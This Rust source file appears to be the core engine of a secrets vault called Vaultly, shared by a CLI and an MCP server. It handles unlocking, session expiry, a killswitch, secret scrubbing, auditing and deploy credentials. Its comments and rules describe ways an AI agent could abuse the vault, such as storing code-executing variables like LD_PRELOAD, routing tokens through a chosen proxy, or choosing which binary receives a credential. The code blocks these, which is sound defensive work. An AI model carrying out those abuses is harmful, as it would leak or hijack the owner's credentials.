//! Vaultly Core Engine — single source of truth for all vault operations.
//! Both CLI and MCP server use this — same permissions, same audit, same security.

use std::fs;
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, Instant};

use base64::Engine as _;
use serde_json::{Map, Value};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};
use tokio::process::Command as TokioCommand;

use crate::approval::OperationScope;
use crate::crypto::SecretMeta;
use crate::deploy::{
    approved_target_script, check_config_account, compare_worker_deployment, current_workspace,
    d1_migration_query_sql, discover_deployment_spec, extract_secret_names, list_migration_files,
    migration_safety_verdict, parse_d1_migration_query, patch_d1_database_id, pending_migrations,
    pin_package_files, pinned_file_drift, read_declared_worker, resolved_npm_scripts,
    target_exec_allowed_keys_for, target_script_workdir, wrangler_d1_bindings,
    wrangler_r2_bindings, ApprovedTargetScript, ConfigFormat, D1Preflight, DeploymentProvider,
    DeploymentResult, DeploymentTarget, ObservedWorker, TargetExecResult, APPROVED_TARGET_SCRIPTS,
    DEFAULT_MIGRATIONS_TABLE, DEFAULT_WRANGLER_CONFIGS, R2_JURISDICTIONS,
};
use crate::error::{Result, VaultError};
use crate::policy::{CallerContext, Operation, PolicyEngine};
use crate::receipt::{OperationState, Verification};
use crate::scrubber::{scrub_output, SecretDetector};
use crate::vault::VaultStore;
use zeroize::{Zeroize, Zeroizing};

pub mod activity;
pub mod copies;
pub mod handover;
pub mod health;
mod ledger;
pub mod netlify;
mod operations;
pub mod pages;
pub mod preflight;
pub mod project;
pub mod rotation;
pub mod scan;
pub mod traps;

pub use operations::{
    printable_ident, Access, ApprovalRequested, Denial, TargetPermissions, VaultPermissions,
};
use operations::{Outcome, Purpose};

/// Detail for `MissingAccountId`: names only the missing key, never the
/// vault's other key names.
const MISSING_ACCOUNT_ID_HINT: &str = "Store the account id as CLOUDFLARE_ACCOUNT_ID";

/// Vault keys that authenticate Cloudflare requests or name their account.
const CF_CREDENTIAL_KEYS: &[&str] = &[
    "CLOUDFLARE_API_TOKEN",
    "CLOUDFLARE_EMAIL",
    "CLOUDFLARE_API_KEY",
    "CLOUDFLARE_ACCOUNT_ID",
];

/// Who issues the credentials that Vaultly presents to a provider itself. A
/// random value in their place cannot work, so rotation refuses them.
pub fn credential_issuer(key: &str) -> Option<&'static str> {
    match key {
        "VERCEL_TOKEN" => Some("Vercel"),
        netlify::TOKEN => Some("Netlify"),
        rotation::NEON_KEY => Some("Neon"),
        _ if CF_CREDENTIAL_KEYS.contains(&key) => Some("Cloudflare"),
        _ => copies::Service::of_token(key).map(copies::Service::name),
    }
}

/// The credentials a deployment of `target` uses.
fn target_credential_keys(target: &DeploymentTarget) -> &'static [&'static str] {
    match target.provider {
        DeploymentProvider::Netlify => &[netlify::TOKEN],
        DeploymentProvider::Pages | DeploymentProvider::Worker => CF_CREDENTIAL_KEYS,
    }
}

/// Who issues a Cloudflare request, for the `cf_write` gate.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CfUse {
    /// An agent- or owner-facing API call: a mutating method needs
    /// `cf_write` on top of `cf_api`.
    Direct,
    /// A fixed request inside an already-authorized deploy or preflight
    /// pipeline (D1/R2/Pages provisioning for a registered target, the
    /// read-only migrations query). The caller chose none of its inputs,
    /// so it is covered by `deploy`/`cf_api` and never by `cf_write`.
    Pipeline,
}

/// Owner options for one deployment ([`VaultEngine::deploy_target_with`]).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct DeployOptions {
    /// Publish a Pages build even when the pre-publication scan flags it (a
    /// stored value, or a compressed asset it cannot scan). Owner only, after
    /// a typed confirmation in the CLI; audited.
    pub allow_secret_in_output: bool,
}

/// Serialize resource provisioning within a process so two concurrent deploys
/// cannot both create the same D1/R2 resource or race on config patching.
static PROVISION_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

/// How long a deploy waits for another process's storage provisioning.
const PROVISION_LOCK_WAIT: Duration = Duration::from_secs(120);

/// Cross-process provisioning lock. Held on a persistent file in the vault
/// store so two Vaultly processes cannot create the same D1/R2 resource.
/// Polled without blocking a runtime thread, with a deadline.
#[cfg(unix)]
async fn acquire_provision_lock(store: &crate::vault::VaultStore) -> Result<std::fs::File> {
    use std::os::unix::fs::OpenOptionsExt;
    use std::os::unix::io::AsRawFd;
    let path = store.dir().join(".provision.lock");
    let file = std::fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(false)
        .mode(0o600)
        .custom_flags(libc::O_NOFOLLOW)
        .open(&path)?;
    let deadline = Instant::now() + PROVISION_LOCK_WAIT;
    loop {
        // SAFETY: the descriptor belongs to `file`, which outlives the call.
        if unsafe { libc::flock(file.as_raw_fd(), libc::LOCK_EX | libc::LOCK_NB) } == 0 {
            return Ok(file);
        }
        let err = std::io::Error::last_os_error();
        if err.raw_os_error() != Some(libc::EWOULDBLOCK) {
            return Err(VaultError::Io(err));
        }
        if Instant::now() >= deadline {
            return Err(VaultError::Io(std::io::Error::new(
                std::io::ErrorKind::TimedOut,
                "provisioning busy: another Vaultly process is creating D1/R2 storage; retry later",
            )));
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

#[cfg(not(unix))]
async fn acquire_provision_lock(_store: &crate::vault::VaultStore) -> Result<()> {
    Ok(())
}

/// Set once a front end decides its environment is agent-controlled (the
/// agent-mode CLI). Provider clients then ignore `HTTPS_PROXY`/`ALL_PROXY`
/// and friends, so an agent cannot route provider tokens through a proxy it
/// chose. Process-wide and one-way: it can be set, never cleared.
static IGNORE_ENV_PROXIES: std::sync::atomic::AtomicBool =
    std::sync::atomic::AtomicBool::new(false);

/// Stop honoring proxy environment variables for every provider HTTP client
/// built afterwards in this process. Call it when the caller's environment
/// is controlled by an agent; owner-run front ends (the MCP server, whose
/// environment comes from the owner's client configuration, and human-mode
/// CLI) keep their configured proxy.
pub fn ignore_env_proxies() {
    IGNORE_ENV_PROXIES.store(true, std::sync::atomic::Ordering::SeqCst);
}

/// Whether [`ignore_env_proxies`] has been called in this process.
pub fn env_proxies_ignored() -> bool {
    IGNORE_ENV_PROXIES.load(std::sync::atomic::Ordering::SeqCst)
}

/// HTTP client for provider calls, with connect and total timeouts so a
/// silent peer or proxy cannot hang a deploy (or the provision lock) forever.
fn http_client() -> Result<reqwest::Client> {
    let mut builder = reqwest::Client::builder()
        .connect_timeout(Duration::from_secs(20))
        .timeout(Duration::from_secs(300));
    if env_proxies_ignored() {
        builder = builder.no_proxy();
    }
    builder.build().map_err(VaultError::CloudflareRequest)
}

/// Result of a paged Cloudflare listing: every item read, and whether the
/// page bound stopped the walk before the listing ended.
#[derive(Debug, Clone, Default)]
pub struct PagedList {
    pub items: Vec<Value>,
    pub truncated: bool,
}

/// Most pages Vaultly reads from one Cloudflare listing.
const CF_MAX_PAGES: usize = 50;

pub const MAX_BUFFER: usize = 5 * 1024 * 1024; // 5MB output cap per stream
pub const DEFAULT_TIMEOUT_MS: u64 = 300_000; // 5 minutes
pub const DEFAULT_SESSION_TTL_MINUTES: u64 = 60; // engine default; MCP passes 120

/// Budget (chars) for failure output surfaced to agents per stream.
/// Deployment subprocess output is already secret-scrubbed by
/// `run_with_secrets` (build output never receives credentials), so the tail
/// is safe to show. Agents cannot diagnose guard refusals from an exit code
/// alone; without the tail every failure needs a human to re-run it.
pub const FAILURE_OUTPUT_CHARS: usize = 2000;

/// Last-`max` chars of trimmed output; empty when there is nothing to show.
fn output_tail(output: &str, max: usize) -> String {
    let trimmed = output.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let chars: Vec<char> = trimmed.chars().collect();
    if chars.len() > max {
        chars[chars.len() - max..].iter().collect()
    } else {
        trimmed.to_string()
    }
}

/// Atomically replace a text file without following a pre-existing symlink.
/// The replacement keeps the original file's permission bits. A symlinked
/// path is refused rather than replaced by a detached copy.
fn atomic_write_text(path: &Path, text: &str) -> Result<()> {
    let meta = fs::symlink_metadata(path)?;
    if meta.file_type().is_symlink() || !meta.is_file() {
        return Err(VaultError::Policy(format!(
            "refusing to rewrite '{}': it is not a regular file (symlink?); update it manually",
            path.display()
        )));
    }
    let tmp = path.with_extension(format!("vaultly-tmp-{}", std::process::id()));
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::{OpenOptionsExt, PermissionsExt};
        options.mode(meta.permissions().mode() & 0o7777);
    }
    let io_context = |what: &str, p: &Path, e: std::io::Error| {
        VaultError::Io(std::io::Error::new(
            e.kind(),
            format!("cannot {what} '{}': {e}", p.display()),
        ))
    };
    let result = (|| -> Result<()> {
        let mut file = options
            .open(&tmp)
            .map_err(|e| io_context("create temporary file", &tmp, e))?;
        // umask may have narrowed the creation mode; restore it exactly.
        file.set_permissions(meta.permissions())
            .map_err(|e| io_context("set permissions of", &tmp, e))?;
        file.write_all(text.as_bytes())
            .map_err(|e| io_context("write temporary file", &tmp, e))?;
        file.sync_all()
            .map_err(|e| io_context("sync temporary file", &tmp, e))?;
        drop(file);
        std::fs::rename(&tmp, path).map_err(|e| io_context("replace", path, e))?;
        Ok(())
    })();
    if result.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

/// Recursively redact JSON string values. Scrubbing serialized JSON as plain
/// text can break JSON syntax and previously fell back to the original,
/// unscrubbed response; redacting decoded strings is fail-closed.
fn scrub_json(value: &Value, secret_values: &[&str]) -> Value {
    match value {
        Value::String(text) => Value::String(scrub_output(text, secret_values)),
        Value::Array(items) => {
            Value::Array(items.iter().map(|v| scrub_json(v, secret_values)).collect())
        }
        Value::Object(map) => Value::Object(
            map.iter()
                .map(|(k, v)| (k.clone(), scrub_json(v, secret_values)))
                .collect(),
        ),
        _ => value.clone(),
    }
}

/// Agents may not store keys whose names are code-executing environment
/// variables (`NODE_OPTIONS`, `BASH_ENV`, `LD_PRELOAD`, ...): the owner's
/// `vaultly run`/`vaultly env` would otherwise hand them control (3.14). The
/// owner can still add such a key in human mode.
fn check_agent_key_name(ctx: &CallerContext, key: &str) -> Result<()> {
    if ctx.is_agent() && crate::env_names::is_sensitive_env_name(key) {
        return Err(VaultError::Policy(format!(
            "'{key}' is a security-sensitive environment variable name; agents cannot store it. The owner can add it in human mode."
        )));
    }
    Ok(())
}

/// Combine scrubbed stdout/stderr tails for agent-facing failure errors.
/// Callers must only pass output that is already secret-scrubbed (or never
/// contained credentials, e.g. credential-free builds).
fn failure_output_detail(stdout: &str, stderr: &str) -> String {
    let mut parts = Vec::new();
    let err = output_tail(stderr, FAILURE_OUTPUT_CHARS);
    if !err.is_empty() {
        parts.push(format!("stderr: {err}"));
    }
    let out = output_tail(stdout, FAILURE_OUTPUT_CHARS);
    if !out.is_empty() {
        parts.push(format!("stdout: {out}"));
    }
    if parts.is_empty() {
        "No output returned".to_string()
    } else {
        parts.join("\n")
    }
}

// Every Unix child starts its own process group. Kill remaining descendants
// when the invocation ends or is cancelled, including holders of output pipes.
#[cfg(unix)]
struct CommandGroup(i32);

/// Process groups of credentialed children that are still running. A signal
/// handler in the embedding binary uses this to stop them before exiting,
/// because destructors do not run when the process is killed by a signal.
#[cfg(unix)]
static ACTIVE_GROUPS: std::sync::Mutex<Vec<i32>> = std::sync::Mutex::new(Vec::new());

#[cfg(unix)]
impl CommandGroup {
    fn new(pgid: i32) -> Self {
        if pgid > 0 {
            ACTIVE_GROUPS
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .push(pgid);
        }
        Self(pgid)
    }
}

#[cfg(unix)]
impl Drop for CommandGroup {
    fn drop(&mut self) {
        if self.0 > 0 {
            ACTIVE_GROUPS
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner)
                .retain(|g| *g != self.0);
            // SAFETY: this positive PID identifies the group created for our
            // child; the negative argument targets that group only.
            unsafe {
                libc::kill(-self.0, libc::SIGKILL);
            }
        }
    }
}

/// Stop every credentialed child process group this process started and has
/// not reaped yet: SIGTERM first, then SIGKILL after `grace`. Call this from
/// a SIGINT/SIGTERM/SIGHUP handler before exiting, so deploy or maintenance
/// children never outlive the CLI holding their credentials. Returns the
/// number of groups signalled.
#[cfg(unix)]
pub fn terminate_child_process_groups(grace: Duration) -> usize {
    let groups: Vec<i32> = ACTIVE_GROUPS
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
        .clone();
    for pgid in &groups {
        // SAFETY: each entry is the positive PID of a group we created.
        unsafe {
            libc::kill(-pgid, libc::SIGTERM);
        }
    }
    if !groups.is_empty() {
        std::thread::sleep(grace);
        for pgid in &groups {
            // SAFETY: as above; a group that already exited yields ESRCH.
            unsafe {
                libc::kill(-pgid, libc::SIGKILL);
            }
        }
    }
    groups.len()
}

/// Options for [`VaultEngine::run`] / [`VaultEngine::run_command`].
/// `None` fields preserve the "inject everything / use default" semantics.
#[derive(Debug, Clone, Default)]
pub struct RunOptions<'a> {
    pub cwd: Option<&'a str>,
    pub timeout_ms: Option<u64>,
    pub allowed_keys: Option<&'a [String]>,
}

#[derive(Debug, Clone)]
pub struct RunResult {
    pub stdout: String,
    pub stderr: String,
    pub code: i32,
    pub secrets_injected: Vec<String>,
    pub scrubbed: bool,
}

#[derive(Debug, Clone)]
pub struct ApiResult {
    pub status: u16,
    pub data: Value,
}
/// Agent-safe summary of a vault that holds Cloudflare credentials.
/// Deliberately NO secret values — only the vault name, auth method, and
/// whether an account ID is present.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CfAccountInfo {
    pub vault: String,
    /// "token", "email+key", or "partial" (incomplete credential set).
    pub auth: String,
    pub has_account_id: bool,
    /// Optional human-readable alias (set via cf_account_label).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub label: Option<String>,
    /// Whether the current agent may read from the Cloudflare API with this
    /// vault.
    pub cf_api: bool,
    /// Whether it may also change Worker secrets and DNS records.
    #[serde(default)]
    pub cf_write: bool,
    /// Whether the current agent may deploy (run) on this vault.
    pub deploy: bool,
}
/// Per-account live health result (from a Cloudflare verify call).
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CfAccountHealth {
    pub vault: String,
    pub ok: bool,
    pub message: String,
}
/// Agent-safe inventory entry for a D1 database, R2 bucket, or KV namespace:
/// the resource name and its non-secret id. Never any stored value.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct StorageResource {
    pub name: String,
    pub id: String,
}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct AuditEntry {
    pub ts: String,
    pub action: String,
    pub detail: String,
    pub caller: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub agent: Option<String>,
    /// Canonical vault the entry is about (absent for store-wide events and
    /// for lines written before this field existed). Audit filters compare
    /// it by equality, never by substring.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vault: Option<String>,
    /// Id shared by every entry of one consequential operation.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub op: Option<String>,
    /// The operation's outcome, on its `RECEIPT` entry.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub receipt: Option<crate::receipt::Receipt>,
}

/// Value-free view of one trashed secret (`list_trash`).
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct TrashMeta {
    pub key: String,
    pub deleted_at: String,
    pub created_at: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub expires_at: Option<String>,
}

/// Integrity state of the owner's `agent-policy.json`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum OwnerPolicyStatus {
    /// No owner policy file: agents get the built-in default.
    Absent,
    /// Sealed file loaded, but the vault is locked so the seal is not yet
    /// verified; the file can only narrow the default until then.
    Pending,
    /// Seal verified with the vault key: the file's grants apply.
    Sealed,
    /// No seal (written by hand or by an older Vaultly): the file can only
    /// narrow the built-in default until the owner runs `vaultly policy seal`.
    Unsealed,
    /// Malformed, unreadable, or the seal does not match: every agent
    /// operation is denied until the owner fixes and re-seals it.
    Invalid(String),
}

/// Outcome of one killswitch step.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum KillStep {
    Done,
    /// Nothing to remove (no entry existed).
    Absent,
    /// Not attempted (custom store that does not manage the OS keychain).
    Skipped,
    Failed(String),
}

#[derive(Debug, Default)]
struct OwnerPolicyState {
    /// `load_default_policy_file` was called: keep the file in sync.
    enabled: bool,
    /// Bytes of the policy file and its seal at the last (re)load, to detect
    /// changes on disk.
    snapshot: Option<(Option<Vec<u8>>, Option<String>)>,
    status: Option<OwnerPolicyStatus>,
    /// Load-time findings that do not invalidate the file (named entries
    /// without `allowed_vaults`), for `policy list` and `doctor`.
    warnings: Vec<String>,
}

pub struct VaultEngine {
    key: Option<Zeroizing<Vec<u8>>>,
    store: VaultStore,
    /// Only the default user vault may control the user's Keychain entry.
    /// Explicit test/custom stores must never clear the real Keychain.
    manages_keychain: bool,
    policy: PolicyEngine,
    unlocked_at: Option<Instant>,
    session_ttl: Duration,
    /// Idle auto-lock: wipe the key after this much inactivity (`None` =
    /// disabled; session TTL still applies). Read from config at unlock time.
    auto_lock: Option<Duration>,
    /// Last successful operation time, for idle auto-lock.
    last_activity: Instant,
    /// Redaction set captured when a session expired *during* an operation
    /// (TTL or idle auto-lock), so the final output scrub that runs after the
    /// tool still knows the values it may have produced. Taken by the next
    /// `all_secret_values`; wiped on explicit lock/kill.
    expired_scrub_set: Option<Zeroizing<Vec<String>>>,
    /// Cloudflare API base URL. Overridable for tests.
    pub cf_base: String,
    /// Vercel API base URL. Overridable for tests.
    pub vercel_base: String,
    /// Netlify API host. Only tests change it.
    netlify_base: String,
    /// Replaces the host of every [`copies::Service`] and of Neon. Only for
    /// tests.
    copy_base: Option<String>,
    /// Owner-configured extra directories searched for credential-receiving
    /// executables after the fixed system directories (`VAULTLY_TRUSTED_PATH`).
    /// Front ends whose environment is agent-controlled (the agent-mode CLI)
    /// must clear this with [`VaultEngine::ignore_trusted_path_env`].
    trusted_extra_dirs: Vec<PathBuf>,
    /// The fixed system directories searched first (always
    /// `TRUSTED_SYSTEM_DIRS` in production; tests replace them so a fake
    /// binary is found even where the real one is installed system-wide).
    trusted_system_dirs: Vec<PathBuf>,
    /// Owner policy file integrity tracking (seal verified after unlock).
    owner_policy: OwnerPolicyState,
    /// Canonical vault of the operation in progress, recorded in its audit
    /// entry's `vault` field.
    op_vault: Option<String>,
    /// The deploy, script, copy or other consequential operation in
    /// progress (see `operations.rs`).
    active: Option<operations::ActiveOperation>,
    /// Receipt of the operation that ended last.
    last_receipt: Option<crate::receipt::Receipt>,
    /// Why the last agent call was refused, until a front end takes it.
    last_denial: Option<Denial>,
    /// Pauses between status checks of a Pages or Netlify deployment.
    pub(crate) pages_status_waits: Vec<Duration>,
    /// DENY audit throttle: last entry per (agent, op, vault) and the number
    /// of denials suppressed since, so an agent cannot flood the log.
    deny_audit: std::collections::HashMap<String, Instant>,
    deny_suppressed: u64,
    /// Refused calls recorded as [`traps::CREDENTIAL_CALL`] in the last minute.
    refused_calls: std::collections::HashMap<String, Instant>,
    /// MCP protocol errors whose audit entry was throttled since the last
    /// `MCP_PROTOCOL_ERROR` entry.
    protocol_suppressed: u64,
    /// Start of the session opened by the first unlock. Agent re-unlocks
    /// (`vault_unlock`) never extend it.
    session_started_at: Option<Instant>,
    /// Test-only replacement for the owner's passwd home (gh config lookup),
    /// so tests never read the real user's gh configuration.
    owner_home_override: Option<PathBuf>,
    /// Pinned agent workspace root (embedders and tests); `None` = the
    /// process working directory. Either way it must be a repository root.
    workspace_root: Option<PathBuf>,
}

impl Drop for VaultEngine {
    /// Defensive wipe: zero the master key buffer even if `lock` was never
    /// called (e.g. the process is dropping the engine without an explicit lock).
    fn drop(&mut self) {
        self.zero_key();
    }
}

impl VaultEngine {
    pub fn new(session_ttl_minutes: Option<u64>) -> Self {
        Self {
            key: None,
            store: VaultStore::new(),
            manages_keychain: true,
            policy: PolicyEngine::new(),
            unlocked_at: None,
            session_ttl: Duration::from_secs(
                (session_ttl_minutes.unwrap_or(DEFAULT_SESSION_TTL_MINUTES)) * 60,
            ),
            auto_lock: None,
            last_activity: Instant::now(),
            expired_scrub_set: None,
            cf_base: "https://api.cloudflare.com/client/v4".to_string(),
            vercel_base: "https://api.vercel.com".to_string(),
            netlify_base: "https://api.netlify.com".to_string(),
            copy_base: None,
            trusted_extra_dirs: std::env::var_os("VAULTLY_TRUSTED_PATH")
                .map(|p| std::env::split_paths(&p).collect())
                .unwrap_or_default(),
            trusted_system_dirs: Self::default_trusted_system_dirs(),
            owner_policy: OwnerPolicyState::default(),
            op_vault: None,
            active: None,
            last_receipt: None,
            last_denial: None,
            pages_status_waits: pages::STATUS_WAITS.to_vec(),
            deny_audit: std::collections::HashMap::new(),
            deny_suppressed: 0,
            refused_calls: std::collections::HashMap::new(),
            protocol_suppressed: 0,
            session_started_at: None,
            owner_home_override: None,
            workspace_root: None,
        }
    }

    /// Stop honoring `VAULTLY_TRUSTED_PATH`. Its value comes from the calling
    /// process's environment, which an agent controls when it runs the CLI;
    /// honoring it would let the agent choose which binary receives a
    /// credential (`gh` on stdin, `npm` with the scoped Cloudflare token).
    pub fn ignore_trusted_path_env(&mut self) {
        self.trusted_extra_dirs.clear();
    }

    /// Pin the workspace root that confines agent adoption, deploy and exec
    /// to `dir` instead of the process working directory (embedders and
    /// tests). The same checks apply: a repository root (`.git` or
    /// `package.json`), never the filesystem root or the home directory.
    pub fn set_workspace_root(&mut self, dir: PathBuf) {
        self.workspace_root = Some(dir);
    }

    /// The checked workspace root (see [`set_workspace_root`](Self::set_workspace_root)).
    fn workspace(&self) -> Result<PathBuf> {
        match &self.workspace_root {
            Some(dir) => {
                let home = dirs::home_dir().and_then(|home| fs::canonicalize(home).ok());
                crate::deploy::check_workspace_root(dir, home.as_deref())
            }
            None => current_workspace(),
        }
        .map_err(VaultError::Policy)
    }

    /// Send every provider request to a fake on this machine, do not wait
    /// between status checks, and find `npm`, `npx` and `gh` only in
    /// `programs` (tests and benchmarks). Only a loopback address is
    /// accepted, so a credential cannot be sent anywhere else.
    pub fn use_fake_provider(&mut self, url: &str, programs: Option<PathBuf>) -> Result<()> {
        let port = url
            .strip_prefix("http://127.0.0.1:")
            .and_then(|port| port.parse::<u16>().ok())
            .ok_or_else(|| {
                VaultError::InvalidRequest("a test provider must be http://127.0.0.1:<port>".into())
            })?;
        self.cf_base = format!("http://127.0.0.1:{port}");
        self.vercel_base = self.cf_base.clone();
        self.netlify_base = self.cf_base.clone();
        self.copy_base = Some(self.cf_base.clone());
        self.pages_status_waits.fill(Duration::ZERO);
        if let Some(programs) = programs {
            self.trust_only(vec![programs, "/usr/bin".into(), "/bin".into()]);
        }
        Ok(())
    }

    /// Explicit store directory (tests). Bypasses VAULTLY_DIR.
    pub fn with_dir(session_ttl_minutes: Option<u64>, dir: PathBuf) -> Self {
        let mut engine = Self::new(session_ttl_minutes);
        // Explicit stores (tests) never read the real user's gh config.
        engine.owner_home_override = Some(dir.join(".owner-home"));
        engine.store = VaultStore::with_dir(dir);
        engine.manages_keychain = false;
        engine
    }

    pub fn store(&self) -> &VaultStore {
        &self.store
    }

    // ─── Lifecycle ────────────────────────────────────────

    pub fn is_initialized(&self) -> bool {
        self.store.is_initialized()
    }

    pub fn is_unlocked(&mut self) -> bool {
        if self.key.is_none() {
            return false;
        }
        // Check TTL
        if let Some(at) = self.unlocked_at {
            if at.elapsed() > self.session_ttl {
                self.lock(CallerContext::owner());
                return false;
            }
        }
        // Status must agree with what the next operation will do: op()
        // enforces the idle auto-lock, so report it here too.
        if self.idle_expired() {
            self.expire_key();
            return false;
        }
        true
    }

    /// Seconds until the session ends: the earlier of the session TTL and
    /// the idle auto-lock deadline (0 when locked).
    pub fn session_expires_in(&self) -> u64 {
        if self.key.is_none() {
            return 0;
        }
        let ttl_left = match self.unlocked_at {
            Some(at) => self.session_ttl.saturating_sub(at.elapsed()),
            None => return 0,
        };
        let idle_left = self
            .auto_lock
            .map(|limit| limit.saturating_sub(self.last_activity.elapsed()))
            .unwrap_or(Duration::MAX);
        ttl_left.min(idle_left).as_secs()
    }

    fn idle_expired(&self) -> bool {
        self.key.is_some()
            && self
                .auto_lock
                .map(|limit| self.last_activity.elapsed() >= limit)
                .unwrap_or(false)
    }

    /// Wipe the key because the session timed out (not an explicit lock):
    /// first capture the redaction set so a response produced by the
    /// operation that crossed the deadline is still scrubbed.
    fn expire_key(&mut self) {
        if self.key.is_some() {
            let mut values = self.collect_secret_values();
            values.extend(
                crate::master_password::redaction_values()
                    .into_iter()
                    .map(|v| v.to_string()),
            );
            self.expired_scrub_set = Some(Zeroizing::new(values));
        }
        self.zero_key();
        // A timed-out session keeps no master-password copy either.
        crate::master_password::clear();
    }

    /// Unlock as the owner (no caller context). Never lifts the killswitch:
    /// use [`reopen_after_killswitch`](Self::reopen_after_killswitch).
    pub fn unlock(&mut self, password: &str) -> Result<()> {
        self.unlock_as(password, CallerContext::owner())
    }

    /// Unlock on behalf of `ctx`. Agent unlocks (MCP startup, `vault_unlock`,
    /// agent-mode CLI) are refused while the killswitch marker exists, are
    /// charged to the agent's rate limit, are audited with the agent's
    /// identity, and never extend the session that the first unlock opened:
    /// once the session TTL has passed, only a restart (the owner) re-opens it.
    pub fn unlock_as(&mut self, password: &str, ctx: &CallerContext) -> Result<()> {
        let agent = ctx.is_agent();
        if agent {
            if self.store.is_killed() {
                return Err(Self::killswitch_error());
            }
            self.policy.charge(ctx)?;
            if let Some(started) = self.session_started_at {
                if started.elapsed() > self.session_ttl {
                    return Err(VaultError::SessionExpired);
                }
            }
        }
        // Verify the password before anything else changes.
        let key = self.store.unlock(password)?;
        if agent && self.store.is_killed() {
            return Err(Self::killswitch_error());
        }
        if agent && self.key.is_some() && self.session_started_at.is_some() {
            // Already unlocked: do not refresh the session clock.
            return Ok(());
        }
        self.key = Some(key);
        let now = Instant::now();
        match (agent, self.session_started_at) {
            (true, Some(started)) => self.unlocked_at = Some(started),
            _ => {
                self.unlocked_at = Some(now);
                self.session_started_at = Some(now);
            }
        }
        self.last_activity = now;
        self.load_auto_lock();
        // The vault key is available now: verify the owner policy seal.
        self.reload_owner_policy();
        self.op_vault = None;
        self.audit("UNLOCK", "Vault unlocked", ctx);
        Ok(())
    }

    fn load_auto_lock(&mut self) {
        if let Ok(config) = self.store.load_config() {
            // 0 means disabled (a zero Duration would wipe the key at the
            // start of every operation); huge values saturate.
            self.auto_lock = config
                .auto_lock_minutes
                .filter(|m| *m > 0)
                .map(|m| Duration::from_secs(m.saturating_mul(60)));
        }
    }

    fn killswitch_error() -> VaultError {
        VaultError::Policy(
            "🚨 Killswitch active — the owner has stopped all vault operations. Agents: stop and report this; do not try to re-open the vault. Owner recovery, at a terminal with the master password typed: VAULTLY_HUMAN_MODE=1 vaultly unlock".to_string(),
        )
    }

    /// Owner-only re-open after `vaultly kill`: verify the typed master
    /// password, remove the killswitch marker and audit the clear. Returns
    /// whether a marker was present. Front ends must only call this for a
    /// verified human at a terminal.
    pub fn reopen_after_killswitch(&mut self, password: &str) -> Result<bool> {
        let key = self.store.unlock(password)?;
        let was_killed = self.store.is_killed();
        if was_killed {
            // Approvals from before the emergency stop never come back.
            self.void_approvals()?;
            self.store.clear_killed()?;
        }
        self.key = Some(key);
        let now = Instant::now();
        self.unlocked_at = Some(now);
        self.session_started_at = Some(now);
        self.last_activity = now;
        self.load_auto_lock();
        self.reload_owner_policy();
        self.op_vault = None;
        if was_killed {
            self.audit(
                "KILLSWITCH_CLEARED",
                "Killswitch cleared by the owner",
                CallerContext::owner(),
            );
        }
        Ok(was_killed)
    }

    /// Rotate the master password: re-encrypt every vault under a new key and
    /// keep this session alive with the new credential. Human-only at the CLI
    /// layer; there is deliberately no MCP tool for it. A policy file sealed
    /// under the old key is re-sealed under the new one inside the store's
    /// rekey transaction (a rolled-back rekey restores the old seal). Owner
    /// approvals are MACed with the old key and stop verifying.
    pub fn rekey(&mut self, old_password: &str, new_password: &str) -> Result<usize> {
        // The store's rewrite transaction re-seals everything keyed from the
        // master key (vault set, owner policy, executable pins) and rolls
        // all of it back together on failure.
        let count = self.store.rekey(old_password, new_password)?;
        let key = self.store.unlock(new_password)?;
        // Prove the committed vault set opens with the new key before
        // reporting success.
        for vault in self.store.try_list_vaults()? {
            self.store.get_secret_entries(&vault, &key).map_err(|e| {
                VaultError::Policy(format!(
                    "master password changed, but vault '{vault}' does not decrypt with the new key ({e}); restore it from a backup"
                ))
            })?;
        }
        self.key = Some(key);
        self.unlocked_at = Some(Instant::now());
        self.session_started_at = self.unlocked_at;
        self.last_activity = Instant::now();
        self.reload_owner_policy();
        // Approvals are signed with the old key, so none verifies any more;
        // record them as ended instead of leaving them looking usable.
        if let Err(e) = self.void_approvals() {
            eprintln!("⚠ Vaultly: old approvals could not be marked as ended: {e}");
        }
        if let Err(e) = self.forget_phones() {
            eprintln!("⚠ Vaultly: the list of paired phones could not be removed: {e}");
        }
        Ok(count)
    }

    /// Lock vault — wipe key from memory
    pub fn lock(&mut self, ctx: &CallerContext) {
        self.wipe_session();
        self.audit("LOCK", "Vault locked", ctx);
    }

    /// Drop the key and every in-memory copy derived from the session.
    fn wipe_session(&mut self) {
        self.zero_key();
        self.expired_scrub_set = None;
        // The process no longer holds any master-password copy, or cached
        // matcher copies of secret values, after a lock.
        crate::master_password::clear();
        crate::scrubber::clear_scrub_cache();
        self.op_vault = None;
    }

    /// Killswitch — emergency lock + clear all session data. Writes a
    /// persistent marker first so a long-running MCP server (separate process)
    /// also refuses further operations (and drops its key) until the owner
